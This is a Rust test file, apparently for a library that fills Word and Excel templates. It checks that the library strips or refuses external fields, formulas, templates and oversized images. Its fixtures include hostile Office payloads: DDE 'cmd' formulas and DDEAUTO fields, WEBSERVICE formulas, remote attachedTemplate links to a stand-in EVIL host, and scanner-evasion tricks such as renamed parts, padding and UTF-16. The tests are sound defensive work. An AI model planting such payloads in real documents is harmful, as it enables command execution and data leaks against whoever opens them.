    // one of the two; whichever it is, the output has one part of that name and no trace of the other.
    let dup = modify(&base_docx(), "word/document.xml", |s| {
        s.replace(
            "Hello",
            &format!(
                "DUP {}",
                field(&[&format!(" INCLUDEPICTURE \"http://{EVIL}/dup.png\" ")])
            ),
        )
    });
    let evil_doc = dup
        .iter()
        .find(|(n, _)| n == "word/document.xml")
        .unwrap()
        .1
        .clone();
    let p = add_part(base_docx(), "word/document.xmX", evil_doc);
    let mut bytes = build(&p);
    let (a, b) = (
        b"word/document.xmX".as_slice(),
        b"word/document.xml".as_slice(),
    );
    let mut i = 0;
    while i + a.len() <= bytes.len() {
        if &bytes[i..i + a.len()] == a {
            bytes[i..i + a.len()].copy_from_slice(b);
            i += a.len();
        } else {
            i += 1;
        }
    }
    match Template::open(bytes).and_then(|t| t.fill(&data(), &strip())) {
        Err(_) => {}
        Ok(out) => {
            let n = names(&out);
            assert_eq!(
                n.iter()
                    .filter(|x| x.as_str() == "word/document.xml")
                    .count(),
                1,
                "{n:?}"
            );
            assert!(!everything(&out).contains(EVIL));
        }
    }
}

// -- Excel formulas -------------------------------------------------------------------------------------

#[test]
fn formulas_in_the_template_can_be_screened() {
    use fetlar::template::FormulaScreen;
    let screen = FormulaScreen::new(|f, _| {
        let u = f.to_ascii_uppercase();
        if u.contains("WEBSERVICE") || u.contains("CMD|") || u.contains("HYPERLINK") {
            Some("not allowed".to_string())
        } else {
            None
        }
    });
    let opts = || {
        FillOptions::default()
            .strip_external(true)
            .screen_formulas(screen.clone())
    };
    let sheet = |inner: &str| {
        modify(&base_xlsx(), "xl/worksheets/sheet1.xml", |s| {
            s.replace("</sheetData>", &format!("{inner}</sheetData>"))
        })
    };
    let cases: Vec<(&str, Parts)> = vec![
        ("cell", sheet("<row r=\"9\"><c r=\"A9\"><f>WEBSERVICE(\"http://x\")</f></c></row>")),
        ("shared master", sheet("<row r=\"9\"><c r=\"A9\"><f t=\"shared\" ref=\"A9:A10\" si=\"0\">WEBSERVICE(\"http://x\")</f></c><c r=\"A10\"><f t=\"shared\" si=\"0\"/></c></row>")),
        ("array", sheet("<row r=\"9\"><c r=\"A9\"><f t=\"array\" ref=\"A9\">WEBSERVICE(\"http://x\")</f></c></row>")),
        ("dde-style", sheet("<row r=\"9\"><c r=\"B9\"><f>cmd|'/c calc'!A0</f></c></row>")),
        ("defined name", modify(&base_xlsx(), "xl/workbook.xml", |s| s.replace("<calcPr", "<definedNames><definedName name=\"evil\">WEBSERVICE(\"http://x\")</definedName></definedNames><calcPr"))),
        ("data validation", modify(&sheet(""), "xl/worksheets/sheet1.xml", |s| s.replace("</worksheet>", "<dataValidations count=\"1\"><dataValidation type=\"custom\" sqref=\"A1\"><formula1>WEBSERVICE(\"http://x\")</formula1></dataValidation></dataValidations></worksheet>"))),
        ("conditional format", modify(&sheet(""), "xl/worksheets/sheet1.xml", |s| s.replace("</worksheet>", "<conditionalFormatting sqref=\"A1\"><cfRule type=\"expression\" dxfId=\"0\" priority=\"1\"><formula>WEBSERVICE(\"http://x\")</formula></cfRule></conditionalFormatting></worksheet>"))),
    ];
    for (what, p) in cases {
        let t = Template::open(build(&p)).unwrap();
        let e = t.fill(&data(), &opts()).unwrap_err().to_string();
        assert!(
            e.contains("not allowed") && e.contains("xl/"),
            "{what}: {e}"
        );
        // Without a screen the library fills it (it never runs formulas).
        assert!(t.fill(&data(), &strip()).is_ok(), "{what}");
    }
    // Ordinary formulas pass and the workbook still recalculates when it opens.
    let p = sheet("<row r=\"9\"><c r=\"A9\"><f>SUM(A1:A8)</f></c></row>");
    let t = Template::open(build(&p)).unwrap();
    let out = t.fill(&data(), &opts()).unwrap();
    assert!(everything(&out).contains("fullCalcOnLoad"));
}

// -- Output size ----------------------------------------------------------------------------------------

#[test]
fn the_uncompressed_output_is_capped() {
    // A loop that writes a lot of text that compresses to almost nothing.
    let p = modify(&base_docx(), "word/document.xml", |s| {
        s.replace(
            "<w:p><w:r><w:t>Hello {{name}}</w:t></w:r></w:p>",
            "<w:p><w:r><w:t>{{#items}}{{v}}{{/items}}</w:t></w:r></w:p>",
        )
    });
    let t = Template::open(build(&p)).unwrap();
    let big = "a".repeat(100_000);
    let items: Vec<_> = (0..300).map(|_| json!({"v": big})).collect();
    let mut o = FillOptions::default();
    o.max_uncompressed_mb = 8;
    let e = t.fill(&json!({"items": items}), &o).unwrap_err();
    assert!(
        matches!(e, fetlar::Error::TooLarge(_)) || e.to_string().contains("limit"),
        "{e}"
    );
    // Within the cap it works.
    let items: Vec<_> = (0..3).map(|_| json!({"v": big})).collect();
    assert!(t.fill(&json!({"items": items}), &o).is_ok());
}

// -- Pictures -------------------------------------------------------------------------------------------

fn png(w: u32, h: u32) -> Vec<u8> {
    // The signature and an IHDR with the size; enough for the size to be read.
    let mut v = b"\x89PNG\r\n\x1a\n".to_vec();
    v.extend_from_slice(&13u32.to_be_bytes());
    v.extend_from_slice(b"IHDR");
    v.extend_from_slice(&w.to_be_bytes());
    v.extend_from_slice(&h.to_be_bytes());
    v.extend_from_slice(&[8, 2, 0, 0, 0]);
    v.extend_from_slice(&[0, 0, 0, 0]);
    v.extend_from_slice(&0u32.to_be_bytes());
    v.extend_from_slice(b"IEND");
    v.extend_from_slice(&[0, 0, 0, 0]);
    v
}

fn b64(b: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut s = String::new();
    for c in b.chunks(3) {
        let n = (u32::from(c[0]) << 16)
            | (u32::from(*c.get(1).unwrap_or(&0)) << 8)
            | u32::from(*c.get(2).unwrap_or(&0));
        for i in 0..4 {
            if i <= c.len() {
                s.push(T[((n >> (18 - 6 * i)) & 63) as usize] as char);
            } else {
                s.push('=');
            }
        }
    }
    s
}

#[test]
fn picture_limits_hold_when_the_value_goes_through_a_formatter() {
    use fetlar::template::ImageAccess;
    let tpl = |inner: &str| {
        let p = modify(&base_docx(), "word/document.xml", |s| {
            s.replace("Hello {{name}}", inner)
        });
        Template::open(build(&p)).unwrap()
    };
    let uri = |w, h| format!("data:image/png;base64,{}", b64(&png(w, h)));
    let opts = |a: ImageAccess| FillOptions::default().images(a);
    let big = uri(20_000, 20_000); // 400 million pixels
                                   // `trim`
    let t = tpl("{{%logo | trim}}");
    let e = t
        .fill(
            &json!({"logo": format!(" {big} ")}),
            &opts(ImageAccess::new().max_pixels(100_000_000)),
        )
        .unwrap_err()
        .to_string();
    assert!(e.contains("pixels"), "{e}");
    // `join` builds the URI from pieces
    let t = tpl("{{%parts | join:\"\"}}");
    let e = t
        .fill(
            &json!({"parts": ["data:", &big[5..]]}),
            &opts(ImageAccess::new()),
        )
        .unwrap_err()
        .to_string();
    assert!(e.contains("pixels"), "{e}");
    // `default` supplies the picture
    let t = tpl(&format!("{{{{%logo | default:\"{big}\"}}}}"));
    let e = t
        .fill(&json!({"logo": ""}), &opts(ImageAccess::new()))
        .unwrap_err()
        .to_string();
    assert!(e.contains("pixels"), "{e}");
    // The number of different pictures.
    let t = tpl("{{%a}}{{%b}}{{%c}}");
    let d = json!({"a": uri(2, 2), "b": uri(3, 3), "c": uri(4, 4)});
    let e = t
        .fill(&d, &opts(ImageAccess::new().max_pictures(2)))
        .unwrap_err()
        .to_string();
    assert!(e.contains("pictures"), "{e}");
    assert!(t
        .fill(&d, &opts(ImageAccess::new().max_pictures(3)))
        .is_ok());
    // Bytes of one picture, counted after decoding.
    let t = tpl("{{%logo | trim}}");
    let e = t
        .fill(
            &json!({"logo": uri(2, 2)}),
            &opts(ImageAccess::new().max_bytes(30)),
        )
        .unwrap_err()
        .to_string();
    assert!(e.contains("bytes"), "{e}");
    // Bytes of all of them.
    let t = tpl("{{%a}}{{%b}}{{%c}}");
    let e = t
        .fill(&d, &opts(ImageAccess::new().max_total_bytes(100)))
        .unwrap_err()
        .to_string();
    assert!(e.contains("together"), "{e}");
    // Inside the limits it works.
    let t = tpl("{{%logo | trim}}");
    assert!(t
        .fill(&json!({"logo": uri(2, 2)}), &opts(ImageAccess::new()))
        .is_ok());
}

// -- Parts are classified by what they are, not by their names -----------------------------------------

fn rename(parts: &Parts, from: &str, to: &str) -> Parts {
    parts
        .iter()
        .map(|(n, b)| {
            (
                if n == from { to.to_string() } else { n.clone() },
                b.clone(),
            )
        })
        .collect()
}

#[test]
fn formulas_are_screened_in_parts_whatever_they_are_called() {
    use fetlar::template::FormulaScreen;
    let screen =
        FormulaScreen::new(|f, _| f.contains("WEBSERVICE").then(|| "not allowed".to_string()));
    let opts = || {
        FillOptions::default()
            .strip_external(true)
            .screen_formulas(screen.clone())
    };
    let evil = |p: &Parts| {
        modify(p, "xl/worksheets/sheet1.xml", |s| {
            s.replace(
                "</sheetData>",
                "<row r=\"9\"><c r=\"A9\"><f>WEBSERVICE(\"http://x\")</f></c></row></sheetData>",
            )
        })
    };
    let wr = "xl/_rels/workbook.xml.rels";
    // The worksheet under another name and extension, an unusual folder, upper case.
    for to in [
        "xl/ws/sheet1.bin",
        "XL/Worksheets/Sheet1.XML",
        "xl/charts/sheet1.xml",
        "xl/drawings/s.dat",
    ] {
        let p = rename(&evil(&base_xlsx()), "xl/worksheets/sheet1.xml", to);
        let target = to.trim_start_matches("xl/").trim_start_matches("XL/");
        let p = modify(&p, wr, |s| s.replace("worksheets/sheet1.xml", target));
        let t = Template::open(build(&p)).unwrap();
        let e = t.fill(&data(), &opts()).unwrap_err().to_string();
        assert!(e.contains("not allowed"), "{to}: {e}");
    }
    // An unreferenced part that is XML is screened too (it is dropped from the output, but be safe).
    let p = add_part(
        evil(&base_xlsx()),
        "xl/hidden/x.bin",
        "<f>WEBSERVICE(\"u\")</f>",
    );
    let t = Template::open(build(&p)).unwrap();
    assert!(t.fill(&data(), &opts()).is_err());
    // A worksheet that is not XML cannot be checked: refused.
    let p = rename(
        &base_xlsx(),
        "xl/worksheets/sheet1.xml",
        "xl/worksheets/sheet1.bin",
    );
    let p = modify(&p, wr, |s| s.replace("sheet1.xml", "sheet1.bin"));
    let p = modify(&p, "xl/worksheets/sheet1.bin", |_| {
        "BIFF\u{1}\u{2}".to_string()
    });
    let e = match Template::open(build(&p)) {
        Ok(t) => t.fill(&data(), &opts()).unwrap_err().to_string(),
        Err(e) => e.to_string(),
    };
    assert!(
        e.contains("not XML") || e.contains("cannot be checked") || e.contains("could not"),
        "{e}"
    );
}

#[test]
fn fields_are_scanned_in_every_xml_part_whatever_it_is_called() {
    let hdr = format!(
        r#"<?xml version="1.0"?><w:hdr xmlns:w="{W}">{}</w:hdr>"#,
        field(&[" DDEAUTO cmd "])
    );
    for name in ["word/header1.dat", "word/header1.XML", "word/h/header1"] {
        let p = add_rel(
            &base_docx(),
            DOCREL,
            &format!(
                "<Relationship Id='rId20' Type='{REL}header' Target='{}'/>",
                name.trim_start_matches("word/")
            ),
        );
        let p = add_part(p, name, hdr.clone());
        let p = modify(&p, "[Content_Types].xml", |s| {
            s.replace(
                "</Types>",
                "<Default Extension=\"dat\" ContentType=\"application/xml\"/></Types>",
            )
        });
        let e = refused(&p);
        assert!(e.contains("DDEAUTO"), "{name}: {e}");
    }
    // Part with a field that nothing refers to: also found (and left out when stripping).
    let p = add_part(base_docx(), "word/loose.bin", hdr.clone());
    let t = Template::open(build(&p)).unwrap();
    let (_, rep) = t.fill_report(&data(), &FillOptions::default()).unwrap();
    assert!(
        rep.warnings.iter().any(|w| w.message.contains("DDEAUTO")),
        "{rep:?}"
    );
    let out = t.fill(&data(), &strip()).unwrap();
    assert!(!names(&out).contains(&"word/loose.bin".to_string()));
    // A part that should be XML but is UTF-16 cannot be scanned: refused.
    let mut u16: Vec<u8> = vec![0xFF, 0xFE];
    u16.extend("<w:hdr/>".encode_utf16().flat_map(u16::to_le_bytes));
    let p = add_rel(
        &base_docx(),
        DOCREL,
        &format!("<Relationship Id='rId20' Type='{REL}header' Target='h.dat'/>"),
    );
    let p = add_part(p, "word/h.dat", u16);
    assert!(refused(&p).contains("External references"));
}

#[test]
fn settings_parts_are_found_by_relationship_not_by_name() {
    let settings = format!(
        r#"<w:settings xmlns:w="{W}" xmlns:r="{R}"><w:attachedTemplate r:id="rId7"/><w:updateFields w:val="true"/></w:settings>"#
    );
    let srels = format!("<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId7' Type='{REL}attachedTemplate' Target='http://{EVIL}/t.dotm' TargetMode='External'/></Relationships>");
    // Settings under another name: refused (a settings relationship must lead to word/settings.xml).
    let p = modify(&base_docx(), DOCREL, |s| {
        s.replace("Target=\"settings.xml\"", "Target=\"other.xml\"")
    });
    let p = rename(&p, "word/settings.xml", "word/other.xml");
    let p = modify(&p, "word/other.xml", |_| settings.clone());
    let p = add_part(p, "word/_rels/other.xml.rels", srels.clone());
    let e = refused(&p);
    assert!(e.contains("not word/settings.xml"), "{e}");
    // The glossary's settings are allowed and cleaned like the document's.
    let p = add_rel(&base_docx(), DOCREL, &format!("<Relationship Id='rId30' Type='{REL}glossaryDocument' Target='glossary/document.xml'/>"));
    let p = add_part(
        p,
        "word/glossary/document.xml",
        format!("<w:glossaryDocument xmlns:w=\"{W}\"/>"),
    );
    let p = add_part(p, "word/glossary/_rels/document.xml.rels", format!("<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId1' Type='{REL}settings' Target='settings.xml'/></Relationships>"));
    let p = add_part(p, "word/glossary/settings.xml", settings.clone());
    let p = add_part(p, "word/glossary/_rels/settings.xml.rels", srels);
    let out = stripped(&p).unwrap();
    let all = everything(&out);
    assert!(
        !all.contains(EVIL) && !all.contains("attachedTemplate") && !all.contains("updateFields"),
        "{all}"
    );
    // An attachedTemplate element in a part that is neither is refused (it cannot be removed safely there).
    let p = in_body(
        &base_docx(),
        "<w:p><w:attachedTemplate r:id=\"rId1\"/></w:p>",
    );
    let _ = stripped(&p).map(|o| assert!(!everything(&o).contains("attachedTemplate")));
}

// -- Fail closed ----------------------------------------------------------------------------------------

#[test]
fn parts_that_cannot_be_read_as_xml_are_refused_not_skipped() {
    use fetlar::template::FormulaScreen;
    let screen =
        FormulaScreen::new(|f, _| f.contains("WEBSERVICE").then(|| "not allowed".to_string()));
    let opts = || {
        FillOptions::default()
            .strip_external(true)
            .screen_formulas(screen.clone())
    };
    let evil = modify(&base_xlsx(), "xl/worksheets/sheet1.xml", |s| {
        s.replace(
            "</sheetData>",
            "<row r=\"9\"><c r=\"A9\"><f>WEBSERVICE(\"http://x\")</f></c></row></sheetData>",
        )
    });
    // A long run of white space before the first tag.
    let padded = modify(&evil, "xl/worksheets/sheet1.xml", |s| {
        format!("{}{s}", " \n".repeat(500))
    });
    let e = Template::open(build(&padded))
        .unwrap()
        .fill(&data(), &opts())
        .unwrap_err()
        .to_string();
    assert!(e.contains("not allowed"), "{e}");
    // The same in UTF-16: cannot be read, so refused.
    let mut u16 = vec![0xFF, 0xFE];
    let sheet = String::from_utf8(
        evil.iter()
            .find(|(n, _)| n == "xl/worksheets/sheet1.xml")
            .unwrap()
            .1
            .clone(),
    )
    .unwrap();
    u16.extend(sheet.encode_utf16().flat_map(u16::to_le_bytes));
    let p: Parts = evil
        .iter()
        .map(|(n, b)| {
            (
                n.clone(),
                if n == "xl/worksheets/sheet1.xml" {
                    u16.clone()
                } else {
                    b.clone()
                },
            )
        })
        .collect();
    let e = match Template::open(build(&p)) {
        Ok(t) => t.fill(&data(), &opts()).unwrap_err().to_string(),
        Err(e) => e.to_string(),
    };
    assert!(!e.is_empty());
    // Binary data that a picture, font or printer relationship leads to is not a problem.
    let p = add_rel(&base_xlsx(), "xl/_rels/workbook.xml.rels", &format!("<Relationship Id=\"rId8\" Type=\"{REL}printerSettings\" Target=\"printerSettings/p1.bin\"/>"));
    let p = add_part(
        p,
        "xl/printerSettings/p1.bin",
        vec![0u8, 1, 2, 0xFF, 0xFE, 0x80],
    );
    assert!(Template::open(build(&p))
        .unwrap()
        .fill(&data(), &opts())
        .is_ok());
    // A field behind a long run of white space in a header.
    let hdr = format!(
        "{}<w:hdr xmlns:w=\"{W}\">{}</w:hdr>",
        " ".repeat(300),
        field(&[" DDEAUTO cmd "])
    );
    let p = add_rel(
        &base_docx(),
        DOCREL,
        &format!("<Relationship Id='rId20' Type='{REL}header' Target='header1.xml'/>"),
    );
    let p = add_part(p, "word/header1.xml", hdr);
    assert!(refused(&p).contains("DDEAUTO"));
}

#[test]
fn removals_in_one_part_add_up() {
    let settings = format!(
        r#"<w:settings xmlns:w="{W}" xmlns:r="{R}"><w:attachedTemplate r:id="rId7"/><w:updateFields w:val="true"/><w:fldSimple w:instr=" PAGE " w:dirty="true"/></w:settings>"#
    );
    let p = modify(&base_docx(), "word/settings.xml", |_| settings.clone());
    let p = add_part(p, "word/_rels/settings.xml.rels", format!("<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId7' Type='{REL}attachedTemplate' Target='http://{EVIL}/t.dotm' TargetMode='External'/></Relationships>"));
    let out = stripped(&p).unwrap();
    let all = everything(&out);
    for gone in ["attachedTemplate", "updateFields", "dirty", EVIL] {
        assert!(!all.contains(gone), "{gone} in {all}");
    }
    assert!(all.contains("PAGE"));
}

#[test]
fn xml_is_xml_whatever_magic_numbers_it_contains() {
    use fetlar::template::FormulaScreen;
    let screen =
        FormulaScreen::new(|f, _| f.contains("WEBSERVICE").then(|| "not allowed".to_string()));
    let opts = || {
        FillOptions::default()
            .strip_external(true)
            .screen_formulas(screen.clone())
    };
    // " EMF" at offset 40 of an XML worksheet.
    let sheet = |lead: &str| {
        modify(&base_xlsx(), "xl/worksheets/sheet1.xml", |s| {
            let body = s.replace(
                "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>",
                "",
            );
            format!("{lead} EMF{body}").replace(
                "</sheetData>",
                "<row r=\"9\"><c r=\"A9\"><f>WEBSERVICE(\"http://x\")</f></c></row></sheetData>",
            )
        })
    };
    // The marker sits at byte 40 (inside a comment-free prefix of white space).
    let lead = format!("<!--{}-->", " ".repeat(33));
    assert_eq!(lead.len(), 40);
    let p = sheet(&lead);
    let text = String::from_utf8(
        p.iter()
            .find(|(n, _)| n == "xl/worksheets/sheet1.xml")
            .unwrap()
            .1
            .clone(),
    )
    .unwrap();
    assert_eq!(&text[40..44], " EMF");
    // Reached by a picture relationship only, and as a worksheet.
    let e = Template::open(build(&p))
        .unwrap()
        .fill(&data(), &opts())
        .unwrap_err()
        .to_string();
    assert!(e.contains("not allowed"), "{e}");
    let img = add_rel(
        &base_xlsx(),
        "xl/_rels/workbook.xml.rels",
        &format!("<Relationship Id=\"rId8\" Type=\"{REL}image\" Target=\"media/x.png\"/>"),
    );
    let img = add_part(img, "xl/media/x.png", text.clone());
    let e = Template::open(build(&img))
        .unwrap()
        .fill(&data(), &opts())
        .unwrap_err()
        .to_string();
    assert!(e.contains("not allowed"), "{e}");
}
